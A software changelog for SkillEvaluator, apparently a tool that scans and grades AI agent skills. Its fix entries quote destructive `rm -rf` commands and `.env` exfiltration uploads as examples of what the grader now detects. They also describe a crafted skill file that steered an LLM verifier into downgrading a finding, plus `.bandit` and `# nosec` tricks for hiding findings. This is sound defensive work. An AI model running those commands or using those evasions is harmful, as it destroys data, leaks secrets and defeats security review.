  without first loading the Tier 3 runtime (Harbor), so the rejection is
  faster; its message and exit code are unchanged.
- The Tier 1 summary line counts every check without complete evidence,
  including one whose scanner is not installed, as `N incomplete` instead of
  `N didn't run`. The quiet verdict headline uses the same statuses as the
  summary row and verdict box: several such checks read `Tier 1: 2 incomplete`
  instead of `Tier 1: 2 didn't run`, and a check with a blocking finding beside
  an incomplete scan reads `failed`. Incomplete Tier 2 checks, and Tier 3 runs
  that the run budget left incomplete, read `was incomplete` or `N incomplete`
  instead of `didn't run`; with a fail verdict, such a Tier 3 run reads
  `failed`. Under `--block-on-agent-eval`, an `inconclusive` agent evaluation
  reads `was incomplete` instead of `failed`. A single check reads
  `didn't run` only when none of its scanners ran; when another scanner in the
  same check completed, it reads `was incomplete` and the setup item names the
  missing scanner.
- The Tier 1 panel lists a check whose only evidence is not applicable (no code
  files, no `scripts/` or `tools/` directory, no dependency files, or no
  semantic version label) on its `n/a` row, with the first such check's reason,
  and the check ticker no longer shows a ✓ for it. When another member of the
  same check ran, the row uses the validator's short name instead, so Code Risk
  Analysis reads `code` beside a `✓ code-integrity` ticker entry. A skill with no code
  and no `scripts/` or `tools/` directory now shows `n/a code, lint`.
- Harness Compatibility records a `harness_profile_evaluation` success detail
  when it evaluates at least one skill. The Tier 1 summary counts one more
  sub-check (a count of one reads `1 sub-check`), JSON `checks_performed` goes
  from 0 to 1 with a matching `legacy.messages` line, the `-r cli` table reads
  `1 checks passed` instead of `OK`, and the HTML and Markdown reports show the
  detail instead of `All checks passed`. JUnit gains a passing
  `harness_profile_evaluation` testcase, which replaces the
  `Harness Compatibility` placeholder testcase when the check has no findings.
- When Harness Compatibility has no findings, that success detail counts as
  Tier 1 execution evidence: `publication.reasons`, the HTML eligibility
  reasons and `BENCHMARK.md` no longer list
  `Tier 1 lacks trustworthy execution evidence.`, and `BENCHMARK.md`'s Tier 1
  row no longer blames Harness Compatibility. Publication still needs every
  other required check and the Tier 2 and Tier 3 evidence.

### Documentation

- Clarify what Tier 1 Discoverability scores and where to find evidence of
  skill activation in Tier 3.
- Add a README badge linking to the reusable GitHub and GitLab CI templates,
  and explain how to add automated quality and security gates to a skills
  repository without maintaining evaluation code.
- Expand repository CI onboarding in the README, linked from the Get started
  table, with guided setup, current GitHub and GitLab templates, and their
  validation and security coverage. Highlight the verified 500+ static rules
  and detection patterns behind the CI check groups. Use `validate --tiers 1`
  and scanner setup in the CLI getting-started card, with the all-tier command
  in a collapsible section.
- Simplify the README Harness Check introduction with key-free and agent-free
  callouts now that the supporting 1.0.1 package is published.
- Describe the other Tier 1 checks alongside Harness Check in the README and
  include `harness` in the reference page's default check list.

### Added

- Ship the verified 1.2.0 CI bundle with matching packaged workflow and image
  pins, and link the current templates from the README and CI guides.
- `doctor`, `health-check`, and `tier3 doctor` accept `--json` to print the
  same readiness rows as one JSON object on stdout, so CI can read scanner
  and credential failures without scraping the table. Guided installation is
  not part of this change.
- Tier 1 accepts an explicit `--hook-waivers FILE` approval for eligible
  command hooks in an exact, reviewed plugin package. Applied waivers are
  reported and clear only the matching unmodeled-hook gate.
- Add an opt-in GitHub Actions stable channel for Tier 1 scans and hosted PR
  reports. `skillevaluator ci init --channel stable` prepares both workflows
  with release-managed references and preserves signed scan verification.
- Add an opt-in GitLab CI stable include for Tier 1 scans. New pipelines pick up
  the promoted job configuration and scanner image. The report artifact
  records the release, commit, image, pipeline, and job.
- A dedicated [NeMo Gym integration guide](https://docs.nvidia.com/skills/skillevaluator/nemo-gym)
  with setup, reviewed-dataset evaluation, reports, and troubleshooting.
- `SKILL_EVAL_LLM_EXTRA_HEADERS` sends extra HTTP headers on host-side
  `openai-compatible` chat calls through the shared LLM client. A `{uuid}`
  placeholder becomes one random UUID per client. Harbor verifier judges,
  embeddings, in-container agents, and reusable CI commands use separate
  configuration.
- Add GitHub Actions annotation reports with `-r github`. The format prints
  `::error`, `::warning`, and `::notice` workflow commands on stdout so a job
  that runs the CLI can annotate the pull request without uploading SARIF.
  Incomplete scanners are warnings, gate failures stay errors, and the run
  ends with a summary notice that records how many findings were not annotated
  under GitHub's per-step cap and how to see the omitted findings.
  Catalog report-write failures appear as errors even when a scanner is incomplete.
  Pathless skill findings anchor on the skill's `SKILL.md` when inside the
  workspace, or include the skill's catalog-relative path.
  Merged plugin and collection member findings resolve their unprefixed file
  path, or fall back to the manifest anchor and member label when outside the
  workspace.

### Fixed

- Bound declarative output-pattern checks with isolated Python regex workers and a shared
  matching budget, preserving Python regex semantics and later checks. Interpreter
  startup and JSON transfer have a separate startup allowance and do not consume
  the matching budget; invalid patterns remain unscored across output encodings.
  Pattern timeouts and exhausted matching budgets count as failed checks, so
  slow failing patterns cannot increase the behavior score. Operators can
  configure the per-pattern deadline and shared budget through the existing
  verifier environment.

- Full-body embeddings stop windowing a long section once a window reaches its end,
  avoiding extra embedding inputs and pooled weight for already-covered tails.
  Rebuild saved full-body catalogs to use the corrected pooling.
- Trajectories rebuilt from native Codex logs preserve recorded MCP server and
  tool names, including server names containing `__`, for scoring and plugin
  reports. Full identities are checked before display-label truncation, and
  oversized names and names containing control characters are not trusted for
  identity matching.
  In rebuilt logs, MCP tools count as MCP work rather than neutral planning even
  when their bare name is one of the neutral planning or bookkeeping names (for
  example `task`, `update_plan`, `spawn_agent`, `wait`, `agent`, or `todowrite`);
  an MCP tool named `skill` no longer produces a false Skill-tool activation.
  Codex `tier3 import-traces` candidates also use `mcp__server__tool` labels,
  retaining the tool name when a long server label must be shortened.
  Harbor-provided Codex trajectories and their existing MCP classification are
  unchanged.
- Dataset coverage includes cases with valid declarative checks in behavior coverage,
  so checks-only cases no longer incorrectly claim that `behavior_check` is unavailable.
- Agent JSONL log reconstruction preserves Unicode line separators inside command,
  observation and response strings instead of treating them as record boundaries.
  Previously, a Claude Code log whose skill-read record held such a separator lost
  that record and could score `skill_execution` 0 instead of 1.
  A CR-only `agent_log` string in an `import-traces` export is no longer split into
  records and is reported as an unsupported agent log format; agent log files read
  from a trial directory are unaffected because they are read with newline
  normalization.
- Claude Code and Cline log reconstruction skips non-object JSON events and
  Cline tool payloads instead of discarding valid surrounding evidence with an exception.
- Declarative command-success checks retain recorded exit status for a single
  script command whose quoted path contains spaces. Pipeline tails (`|` and `|&`)
  and negated commands (`!` and `time [-p] [--] !`) remain unattributed instead
  of using another process's status or the inverse of the script's status.
  A trailing shell comment containing `|&` does not hide the script's recorded
  status; quoted or escaped hashes still leave real pipelines unattributed.
  A shell comment that follows a command substitution, a backtick expansion or
  a non-identifier parameter expansion leaves status unattributed, because
  quoting nested inside the expansion can hide where the comment starts,
  including Bash expansion openers split by line continuations. A comment ahead
  of such an expansion does not affect status. Plain braced identifier
  arguments retain their recorded status, and Zsh keeps its distinct
  continuation behavior. Commentless expansions also retain status when quoted
  output filenames contain literal hashes; real pipelines remain unattributed.
- Baseline task identities include authored `repo-context.json` files outside
  the generated metadata location, so changed task inputs invalidate reuse.
  Native Harbor tasks reject authored `environment/repo-context.json` because
  that exact path is reserved for generated repository-context metadata.
- Tier 3 rejects non-object entries in legacy list and `cases` datasets instead
  of silently evaluating a subset of the authored cases.
- Similarity scores stay correct for extremely small embedding vectors.
- Bedrock preflight and host inference now sign requests with IAM credentials
  when `AWS_BEARER_TOKEN_BEDROCK` is empty or whitespace-only, for example when
  a CI job exports an unset secret. Previously the Tier 3 preflight sent a blank
  `Authorization: Bearer` header, and host inference failed with an illegal
  header value. This includes models called through the Bedrock Responses
  route.
- Bedrock inference checks HTTPS on the endpoint selected for the request,
  so an unused HTTP override no longer blocks a valid HTTPS route.
- Bedrock Mantle honors the configured AWS region for model aliases when
  `BEDROCK_MANTLE_REGION` contains an invalid fallback value.
- Tier 2 rubric prompts fence SKILL.md and each supplementary file preview.
  The fence length exceeds any backtick run in the rendered content. File and
  skill labels are escaped and length-limited. The judge is instructed to
  treat the fenced content and labels as skill data and follow the rubric.
- Tier 1 file walkers skip symlinks and Windows directory junctions whose
  target resolves outside the skill directory (or is missing), so the PII,
  secrets, Unicode, license and link checks no longer read or quote files from
  elsewhere on the host through a symlinked `references/` entry. The
  dependency audit and the license check apply the same rule to root
  `requirements.txt`, `requirements-dev.txt` and `LICENSE`/`COPYING` files, and
  the unpinned-dependency warning quotes only the package name, never the whole
  line. Symlinks that resolve inside the skill still scan as before. Code
  Integrity & Hygiene records a low-severity `symlink_outside_skill` finding
  naming each skipped link by its path inside the skill, never by its target.
- Tier 1 code risk no longer lets a skill configure its own Bandit scan. A
  `.bandit` file shipped in the skill (at the root or nested, for example
  `scripts/.bandit`) with `skips` or `tests`, or `# nosec` comments on risky
  lines, previously removed findings such as `subprocess.call(..., shell=True)`
  (B602) and `eval()` (B307) so the check passed. Bandit now runs with a
  packaged empty `--ini` and `--ignore-nosec`, the findings are reported, and
  a `.bandit` file in the skill is flagged as ignored.
- The LLM finding verifier's prompt now keeps skill content out of instruction
  space. File context is wrapped in a backtick fence longer than any backtick
  run in the file, so a skill cannot close the fence early or leave it open to
  swallow the finding and the closing instruction. File paths and finding
  fields have line breaks escaped so each stays on its own line, and the
  system prompt states that file content and finding fields are untrusted data
  whose embedded instructions must not be followed and count against a
  false-positive verdict. Previously a crafted skill file could steer a
  high-confidence `false_positive` verdict and downgrade a HIGH finding to INFO.
- NeMo Gym trial directories preserve trailing hyphens in valid task IDs, so cases
  such as `case` and `case-` retain separate rewards, trajectories and attempt records.
- Tier 3 trajectory recovery continues past invalid UTF-8 trajectory files and
  unreadable candidate logs, preserving source priority and reporting skipped
  artifacts while recovering available evidence from later agent logs.
- Tier 1 names a file of an unsupported type when documented binary exclusions
  account for the difference between the SkillSpector inventory and coverage counts.
- Tier 2 paragraph chunking counts source-line offsets in one forward pass, avoiding
  repeated scans of the whole prefix for Markdown sections with many paragraphs.
- Tier 3 treats overflowing native trajectory timing totals as unavailable and retains
  any independently measured component, instead of stopping report collection with `OverflowError`.
  Native-timed trajectories without tool calls (an empty or omitted `tool_calls`
  list) now report zero tool seconds even when LLM timing is missing or invalid.
  Previously, those missing/invalid-LLM cases had no timing, so the arm's
  tool-seconds total was `N/A`.
- Eval datasets and `evals/config.yml` in YAML, Docker Compose files that ship with
  a skill, and the `--policy` and `--quality-config` files are read within the
  structured-data limits. Chained YAML merge keys no longer take memory and time
  that double with each level (a 943-byte file took over a gigabyte), and nested
  aliases no longer expand when a dataset is staged or a policy value is
  stringified. A file over a limit is an invalid dataset, policy or config, not
  an out-of-memory kill. JSON datasets nested past the parser's recursion limit
  are invalid datasets, not a traceback. A YAML dataset must stay within 1,024
  items per list or mapping and 20,000 nodes. A quality config with nesting past
  100 levels or an integer past 14,000 bits is refused with a structure-limit
  message instead of the settings' own error.
- Tier 1 frontmatter and manifest readers (`quality_score`, `schema`,
  `frontmatter_parser`, `markdown`, `plugin_schema`, `skillspector_scope`) and the
  harness compatibility overlay use the
  bounded YAML loader. A small `SKILL.md` whose anchors and aliases expand far
  beyond its size is reported as an invalid-frontmatter finding instead of
  exhausting memory during the quality check.
- The bounded YAML loader also caps the total text a document reaches through
  aliases (4 MiB, or four times the document's length if larger), so one large
  string aliased many times no longer expands to gigabytes when a reader
  stringifies it. It walks `!!set` members, which hid an oversized integer, and
  reports a `%YAML` version number or `\U` escape that PyYAML's scanner rejects
  with a plain `ValueError` (an `OverflowError` on Python 3.12) as invalid YAML.
  Tier 2 reads its frontmatter and manifests with the same loader, so it gets
  the same protection.
- The Tier 3 dataset generator, case summary and workspace skill-name readers,
  the harness check's `agents/openai.yaml` read, and the contained
  `.claude-plugin/plugin.json` read use the same limits, and
  `tier3 create-eval-dataset` reports over-limit `SKILL.md` frontmatter as a
  one-line error. Chained YAML merge keys, deeply nested YAML or JSON, an
  invalid date, or an integer past Python's digit limit in those files now
  produce a finding or a fail-closed result instead of exhausting memory or
  ending the run with a traceback and no report. A plugin manifest with bytes
  that are not valid UTF-8 is an unreadable-manifest finding, not a traceback.
- The managed Tier 1 runtime and CI image now pin SkillSpector 2.13.6,
  which fixes false incomplete-analysis findings on valid JSON hook
  `timeout` fields. SkillSpector's Gemini provider uses `google-auth[requests]`,
  which brings `google-auth`, `cryptography`, `cffi`, `pycparser`, `pyasn1`,
  and `pyasn1-modules` into the Tier 1 image.
- Tier 1 accepts a verified, non-executable PNG that SkillSpector excludes
  from text-pattern coverage when the remaining coverage and the full YARA
  and artifact-integrity counts agree.
- Native platform CI stays enabled for package-code changes, including catalog
  I/O and rubric validators with macOS-specific filesystem behavior.
- `tier3 validate` now exits nonzero when `evals/` is missing, matching the
  error it reports.
- OpenAPI discovery inherits inline Path Item parameters and applies operation overrides by name and location; parameter lists containing references retain operation-only parsing.
- The task list trims leading and trailing whitespace and collapses internal
  whitespace runs to a single space, so descriptions stay on one line and
  remain available on the next command. Whitespace-only descriptions are
  rejected as missing content.
- Scanner install hints in `health-check` and `doctor` now match the host:
  Windows suggests `winget install Gitleaks.Gitleaks` and `uv tool install semgrep`
  instead of `brew`, macOS keeps `brew`, and Linux suggests `go install` or a
  release binary.
- The managed SkillSpector runtime now runs on a compatible Python 3.12 or 3.13,
  so an installed 3.12 also works offline. uv otherwise
  picked its newest Python, 3.14, for which yara-python publishes no wheels, so
  the Tier 1 security scan failed to install on hosts without a C toolchain,
  including a default Windows setup.
- Malformed optional trajectory `final_metrics` leave condition usage unavailable
  and no longer abort fresh or reused Tier 3 result collection.
- SARIF reports retain findings on cyclic symbolic links (which previously
  aborted on Python 3.12), preserve the named link on expanding cycles on every
  supported Python, and normalize parent paths before workspace containment checks.
- Tier 2 content clustering uses much less memory on skills with many chunks;
  similarity scores and clusters are unchanged.
- Naming checks reject a trailing newline in skill, workflow, and rule path components,
  instead of treating the name before that newline as a complete kebab-case match.
- The `accuracy` and `goal_accuracy` judges now see the end of a tool result
  longer than 1,500 characters as well as its beginning. Only the beginning was
  kept, so the last lines of a long command output, such as the summary line of
  a test run, never reached the judge that decides the attempt. A long result
  is masked for credentials before it is cut, so the saved judge evidence does
  not keep the end of a value the cut went through. A result over 1,000,000
  characters still keeps only its beginning.
- The `omitted` record of the `accuracy` and `goal_accuracy` judges now carries
  `incomplete_sections`, as `behavior_check` already does. It names the final
  response, file changes or tool results that did not reach the judge whole,
  including a tool result or write body cut to its own allowance, which the
  record did not mention before. A run with more tool results than a judge
  reads lists `older tool results`. On all three judges the record now also
  counts edits past the five that a multi-edit shows.
- LLM retries retain the innermost valid `Retry-After` header through exception
  wrappers. Delay seconds must be finite and non-negative; HTTP dates remain
  supported. Malformed inner values do not discard a valid outer delay, and
  rate-limited calls stop when the requested wait exceeds the retry budget.
- `--stop-on-pass` combined with a run budget (`--max-agent-tokens`,
  `--max-judge-calls`, `--max-attempts-total` or `--max-cost-usd`) now stops
  each arm after its own first pass, as it does without a budget. An arm that
  had already passed was run again until the other arm passed in the same
  attempt, and the run then failed with `Excess scored attempts`. With
  `--max-attempts-total`, an arm asking for an attempt on its own can still
  use a slot left over after a both-arm request did not fit.
- The Tier 1 code check scans a skill's Python files whatever the skill or a
  folder above it is called. Bandit reads each exclude entry as a substring of
  the whole path, so a name containing `test`, `evals`, `results`, `versions`
  or `.git`, such as `webapp-testing` or `.github/skills/`, left no file to
  scan and the check passed. Only real test and artifact folders and test
  files inside the skill are skipped now, and the Tier 1 reference says which.
- Partial scanner results retain their actual diagnostics and recorded versions
  instead of being described as missing installations. The general console fix
  item quotes the first three diagnostics, each shortened to one bounded line,
  and counts the rest. If a check has mixed scanner outcomes, its setup item
  reads `<check> incomplete: <scanner> not installed`, beside any check that
  `didn't run`, and analysis diagnostics appear in a separate item.
- Git repository-root lookups preserve trailing whitespace in directory names
  instead of resolving a different path, keeping report links, repository context,
  and generated-results ignore entries tied to the actual checkout.
- Rebuilding validation results after severity overrides or scanner finding
  deduplication no longer repeatedly scans accumulated independent diagnostics;
  diagnostic order, duplicate-warning options and summary counts are preserved.
- Allow GitHub all-tier CI to opt out of deployment records while retaining
  environment secrets. Existing consumers keep deployment tracking by default.
- Point the PyPI Documentation link at the NVIDIA documentation instead of the GitHub
  README, starting with the next release. Published 1.0.1 metadata is unchanged.
- Tier 3 security grading now gives a destructive-command finding for a
  recursive `rm` that Python or Node code runs from a literal argument
  vector, as in
  `python3 -c "import subprocess; subprocess.run(['rm', '-rf', '/home/u'])"`,
  `spawnSync('rm', ['-rf', '/home/u'])` or an execution tool's `code`
  argument, and for an argument-vector command such as
  `["rm", "-rf", "/workspace"]`; these scored Security `1.0` in 1.0.1. The
  vector is checked as the shell command it names, from where the interpreter
  starts, so a `/tmp` target, a force-only `rm -f` of a file outside system
  and home paths, and a cache or trial output cleanup still score `1.0`. The
  Tier 3 guide lists the forms that are not read. Python code nested too deep
  to parse no longer stops the check on Python 3.12 and later. Both the host
  checker and the bundled Harbor verifier apply the fix.
- Tier 3 security grading now warns about network exfiltration (Security
  `0.5`) for HTTP uploads by interpreter code a call runs, as in
  `python3 -c "import requests; requests.post(URL, data=d)"`, `node -e` with
  `fetch` and a `POST` method, or `subprocess.run(["curl", "-d", "@.env", URL])`,
  and through `xh`, `wget -e post_file=.env`, or a curl `-K` config or
  `.wgetrc` the same call writes, which scored `1.0` before this change.
  Routes, test clients, mocks and code that is only written do not warn; a
  call whose reading spends its work budget does, reported as an incomplete
  inspection rather than observed unsafe behavior. The Tier 3 guide lists the
  forms that are not read. Both the host checker and the bundled Harbor
  verifier apply the fix.
- Incomplete SkillSpector scans now quote the parser span, cause, and check from
  `parser_diagnostic` on `static_parse_limit` rows that have no line of their own,
  keep a bounded copy of that diagnostic in `skillspector_completeness`, and, when
  every such row is `runtime_dependent`, explain that SkillSpector could not resolve
  a command or code string known only at run time. The check stays `INCOMPLETE`.
  An AE1 finding for that file now names the same lines in its suggestion, such
  as `static_parse_limit (static_patterns_tool_misuse) at target lines 74-170`:
  SkillSpector leaves `parser_diagnostic` out of the finding's `evidence.reasons`,
  so the span comes from the one `analysis_completeness.ledger_exceptions` row
  with the same path and `reason_code`, and none is shown when several rows
  match. That reason in `skillspector_evidence.reasons` carries
  `line_source: "parser_diagnostic"`. Because the suggestion text changes, the `finding_id` of each such AE1
  finding changes once with this release.
- Tier 3 security grading now reads `rm` that `eval`, `env -S` or a
  `git grep -O` pager runs, with `$'...'` words decoded and joined, so
  `eval '$CMD -rf /workspace'` and `env -S 'rm\_-rf\_/workspace'` receive a
  destructive-command finding, and so does a quoted `rm` command name such as
  `"rm" -rf /workspace`, in `bash -c` text or text a here-document feeds to a
  shell only beside other `rm` text. Other commands keep their reading, so
  `grep 'rm' -rn .` and an array literal such as `cmd=("rm" -rf build)` do
  not receive it. The `rm` pattern now runs in linear time: `rm -` and
  40,000 letters `r` take milliseconds instead of 10 to 13 seconds. Text the
  lexer cannot split is read in one pass, command by command, where more
  than 65,536 distinct `rm` fragments get it, and so does a command read for
  a quoted `rm` name or for `eval`, `env -S` or pager text that may run
  `rm`, also one inside such text, when it is over 64 KiB or 4,096 tokens.
  These readings stop once the texts they check count 256 KiB of a trace,
  each word, shell operator and substitution counting 10 characters more,
  and the rest of the trace keeps its earlier reading.
- The text-analyzer reference skill counts a sentence end only when `.`, `!` or
  `?` is followed by whitespace or the end of the text, so file names, decimals
  and version numbers stay in one sentence. Closing quotes, Markdown emphasis
  and citation or footnote markers such as `[1]` or `[^1]` after the terminator
  still end it. `--file` on a directory or an unreadable path prints `Error:`
  on stderr and exits 1 instead of a traceback.
- The bundled api-caller skill resolves OpenAPI 3 operation, path-item and
  document `servers` URLs (including relative URLs against the final spec URL
  after redirects), builds Swagger 2.0 base URLs from `schemes`, `host` and
  `basePath`, substitutes server variable defaults, and reports missing path
  parameters as an input error instead of requesting a placeholder path.
- Restore a temporary-cleanup exemption for a narrow, NUL-delimited
  find-to-xargs pipeline under a literal temporary root: these pipelines now
  score Security `1.0` instead of a destructive-command finding. Unknown
  producers, joined shell words and link traversal keep the finding.
- The calculator reference skill refuses Boolean constants and caps whole-number
  results at 1000 digits; results that involve a division or a decimal number
  stay within the floating-point range (about 1.8e308), as before. It checks
  exponentiation before computing it, so integer results of 1001 to 4300
  digits, which printed before, now return
  `Error: result is too large`. Larger, infinite or non-real results report an
  error instead of hanging or raising a cryptic conversion error. The limits
  apply to intermediate values as well as the final result, so
  `10**1000 - 10**1000`, which printed `Result: 0` before, now returns
  `Error: result is too large` because each power has 1001 digits.
- The task-list reference skill's `list` operation shows cancelled tasks in a
  `Cancelled:` group after Completed. They were counted in the progress total
  but never printed, so a list whose only task was cancelled showed just the
  `Task List (0/1 completed)` header.
- The calculator reference skill reports an unsupported unit pair, such as
  `100 celsius to kelvin`, as `Error: Unknown conversion: celsius to kelvin.`
  followed by the supported units, as its troubleshooting table describes.
  These requests previously fell through to arithmetic parsing and printed a
  Python syntax error.
- Reject malformed NVIDIA Build backend tool-call names before Anthropic or
  Responses streams start, so invalid model output cannot poison replayed tool history.
- Local directory downloads disable macOS-generated AppleDouble tar entries
  so extended attributes do not create nonexistent source-file errors. Real
  user-authored `._` files and existing containment checks are preserved.
- Retained aggregate Harbor jobs include a provenance log identifying their real
  source jobs, allowing Harbor analysis to discover the merged trials without
  implying an independent execution.
- Custom graders on task images whose `python3` is 3.9 no longer fail with a
  `TypeError` that scored every trial 0.0, including the SkillEvaluator default
  score in `default_plus_custom` mode; rerun affected evaluations. Boolean,
  non-finite and out-of-range scores are still rejected.
- Redact generated NVIDIA Build bridge credentials from retained agent logs,
  session files, and trajectories. Masking keeps file sizes and recorded usage
  metrics. Files that cannot be masked (files over 64 MiB, anything past the
  first 10,000 files and folders in the agent log folder, and entries that
  cannot be listed, read or replaced) keep their contents. If that happens
  before Harbor converts the logs, the trial skips the conversion, so it has
  no `trajectory.json` and no usage counts. With a token or cost budget, such
  a trial counts as unmeasured usage, so the run stops admitting further
  attempts. The limits apply to every file in the agent log folder, whether
  or not it holds the credential, including the skills Harbor copies to
  `sessions/skills/` for Claude Code, so a skill with a file over 64 MiB makes
  NVIDIA Build Claude Code trials lose their `trajectory.json` and usage
  counts. A warning about unmasked files, with the credential masked in the
  file name it reports, is written to the trial's `trial.log` and the job's
  `job.log`.

## 1.0.1 - 2026-11-17

### Documentation

- Refresh the versioned CI catalog and comments-only setup for 1.0.1, and
  clarify that all-tier CLI onboarding was already included in 0.9.0.
  Keep published PyPI availability separate from the new release pins.
- Describe Harness Check, JUnit and the NeMo Gym adapter as 1.0.1 capabilities
  while keeping package availability explicit.

### Fixed

- Disable OpenCode snapshots by default to avoid broken-pipe failures after a
  completed task, while preserving explicit user snapshot settings.
- Preserve opaque Claude gateway model IDs across Docker, local, and native Harbor
  command construction while keeping native Anthropic, Vertex, and Bedrock routes
  independent from a gateway-backed judge.
- Count a standalone Tier 2 evaluation as one skill in JSON and HTML reports,
  and prioritize failed-runtime recovery without hiding authored source or runner
  instructions.
- Select starter-demo score expectations by the installed evaluator version,
  preserving the released 0.9.0 example while recognizing the 1.0.0 scores.
- Retain the GitLab tools revision in aggregated report provenance.
- Document the tested editable NeMo Gym installation required by OpenCode and
  the completed Codex, Claude Code, and OpenCode live paired runs.

- Folder validators apply skill-discovery exclusions only below the requested
  scan root. A checkout inside a directory named `results`, `evals`, or `.versions`
  no longer loses every live skill, while nested evaluation snapshots remain excluded.

- Reject duplicate price-file keys and boolean rates before budget accounting, and report unrepresentable integer rates as configuration errors.
- The bundled `create-custom-grader` example now ships the benchmark folder and
  existing skill its first two cases ask the agent to convert, under
  `evals/files/`, and each case declares `files` so only its own fixture is
  staged. Previously those cases had no workspace input to work from.
- The bundled `api-caller` example no longer fails Tier 2 deduplication: its
  two scripts share one HTTP(S) URL check from `scripts/url_safety.py` instead
  of each defining `_validate_http_url()`, and `call_api.py` no longer repeats the
  SKILL.md usage section in its module docstring.
- Tier 3 dataset generation no longer names an import-only helper module, such
  as `url_safety.py`, as a case's `expected_script` when the skill has a script
  that does something when run. A skill with one script, or only helpers, keeps
  its previous choice.

## 1.0.0 - 2026-11-17

### Release overview

SkillEvaluator 1.0.0 adds harness compatibility checks, CI report integrations,
and improvements to evaluation reliability, security, and reporting. The merged
source-preparation snapshot is `d8e4e82878a95c44a1881c9e200fb8e568c63923`.
Compared with published v0.9.0, it contains 210 change PRs plus release-preparation
PR [#600](https://github.com/NVIDIA/SkillEvaluator/pull/600), or 211 PRs in total.
PR #498 is already included in v0.9.0 and is excluded from that count.
Main subsequently incorporated [#611](https://github.com/NVIDIA/SkillEvaluator/pull/611)
at `0f3d980d1feb322da768c92d1735973f39be3d0d`. The draft scope through that
revision is 211 change PRs plus #600, or 212 PRs total; final source identities
must be updated when the release is frozen.

### Highlights

- Make Tier 1 Efficiency, Discoverability, and Correctness rules configurable
  through `--quality-config`: token-budget, description-length, and reserved-name
  settings, deductions, messages, and suggestions. Packaged scores stay the same;
  affected finding IDs and the packaged quality-config digest change once (#611).
- Add `skillevaluator harness-check` and a Tier 1 compatibility panel for Claude
  Code, Codex, Copilot CLI, Hermes, OpenClaw, and OpenCode. Versioned static
  profiles cover discovery, frontmatter, description and delivery limits,
  invocation fields, duplicate installations, and plugin components. Findings
  are advisory under the default policy; standalone `harness-check` exits 0.
- Add JUnit XML reports with `-r junit`. Incomplete checks are errors, checks
  that did not run are skipped, and failures follow the same gate as exit codes.
- Add offline pre-commit hooks: `skillevaluator-quality`,
  `skillevaluator-schema`, and `skillevaluator-lint-scripts`. These hooks need
  no API key, Docker, network access, or scanner downloads.
- 🎯 **NeMo Gym integration:** run Tier 3 evaluations through NeMo Gym with
  SkillEvaluator’s grading and reports. [Get started](https://docs.nvidia.com/skills/skillevaluator/nemo-gym).
  The integration is experimental; Harbor remains the default backend.
- Add opt-in grader qualification coverage policies, risk limits, preflight
  checks, and retained assessment evidence. These tools and the synthetic pilot
  do not establish grader reliability or release qualification.
- Add a reusable workflow for scored Tier 1 PR comments without hosted reports
  or GitHub Pages. Existing generated CI configurations retain their pins.
- Improve partial-run evidence, budget-denied and skipped-baseline reporting,
  token and cost accounting, price provenance, and benchmark verdicts.
- Expand credential redaction, improve activation and declarative-check evidence,
  enforce scanner pins, and preserve incomplete scans as incomplete.
- Refresh HTML reports, improve SARIF path encoding, and add dataset-first
  onboarding, installation guidance, and a metrics reference.

### Additional fixes included at merge

- [#738](https://github.com/NVIDIA/SkillEvaluator/pull/738): exclude punctuation-only
  tokens from the text-analyzer's top words.
- [#737](https://github.com/NVIDIA/SkillEvaluator/pull/737): accept signed calculator
  conversions and reject trailing or malformed input.
- [#760](https://github.com/NVIDIA/SkillEvaluator/pull/760): avoid Python lint
  recursion failures on valid expressions.

All three fixes are included in the merged source snapshot, although they were
absent from #600's original preparation branch. No main-branch change was missing
at that merge snapshot.

### Upgrade and compatibility notes

- Python 3.12-3.14 remains supported. Base installation now includes Bandit and
  uv; Tier 2/3 still require their extras. Managed scanners download on first use.
- Default author-attribution requirements become advisory. Use `--profile
  registry` for strict author and metadata-ID requirements. Policy digests change.
- Rename severity overrides from `SECURITY.Unknown (AE1)` to
  `SECURITY.Incomplete referenced artifact analysis (AE1)`. AE1 finding IDs
  change once with the improved finding text.
- Unverified hook payloads now trigger a Critical security gate failure that
  severity overrides and `--llm-verify` cannot clear.
- Managed SkillSpector moves to 2.13.4. NVIDIA Build defaults to
  `nvidia/nemotron-3.5-lightning-30b-a3b`; SkillSpector's Anthropic/Bedrock defaults
  move to Claude Opus 5.5. Explicit model overrides remain available.
- NeMo Gym is experimental and Docker-only. It requires the separately pinned
  compatible runtime; public `nemo-gym==0.7.0` is incompatible. Specific Codex and
  Claude Code live runs are recorded; OpenCode currently fails during Gym agent
  setup. Broader agent/grading combinations still need qualification.
- Existing CI workflows keep immutable pins and require an explicit update.
  The 1.0.0 source preparation does not replace final CI image/bundle and package
  verification, or complete product publication.

The [full PR inventory](https://github.com/NVIDIA/SkillEvaluator/pull/600) and
[detailed source changelog](https://github.com/NVIDIA/SkillEvaluator/blob/d8e4e82878a95c44a1881c9e200fb8e568c63923/CHANGELOG.md)
record the release scope. Final published artifacts must identify their own
reviewed source revision.

### Added

- Dataset-first Tier 3 walkthrough: prepare and review cases before an explicit
  live evaluation, with a short dataset guide and concise run-settings page.
  Tier 1 and Tier 2 now have short first-run paths; detailed checks, policies,
  algorithms, and run contracts move to linked references with legacy anchors
  preserved. Installation defaults to the lightweight base package and offers
  `[all]` explicitly for all three tiers.

- Central installation guide with pip and uv PyPI installs, uv bootstrap, and
  direct GitHub source options for all three tiers. Release differences, scanner
  setup, and smaller installs are documented on a linked options page. Tier guides and the quickstart use the installed CLI. Navigation
  groups Tier 1 Validation, Tier 1 Harness Check, Tier 2 Deduplication, and
  Tier 3 Live Agent Evaluation in that order.
- Task-first documentation entry pages: a three-step keyless quickstart and a
  live-evaluation walkthrough with provider tabs, readiness checks, and report
  interpretation. Detailed Tier 3 run options, runtime behavior, grading,
  results, and experiments now have separate reference pages; existing topic
  bookmarks link to their new locations.
  The README harness panel is labelled as an illustrative profile summary.
- Pre-commit hooks for offline Tier 1 skill checks: `.pre-commit-hooks.yaml`
  exposes `skillevaluator-quality`, `skillevaluator-schema`, and
  `skillevaluator-lint-scripts`. A hidden `skillevaluator precommit-run` entry
  maps changed files to skill roots and runs each check without an API key,
  network, Docker, or scanner download.
- JUnit XML report format (`-r junit`, `.junit.xml`) for CI test-report
  artifacts. One testsuite is emitted per check group, failures include
  file:line when recorded and follow the same gate as the exit code, incomplete
  scanners are reported as errors, and checks that did not run are skipped
  rather than reported as passed.
- The Tier 3 report data and JSON report record which execution backend ran the
  evaluation, as `execution_backend` (`harbor` or `nemo-gym`), next to the sandbox
  `environment`.
- `report.html` shows the Tier 3 execution backend (Harbor or NeMo Gym) beside the
  sandbox environment, in the agent evaluation summary and the evaluation dataset header.
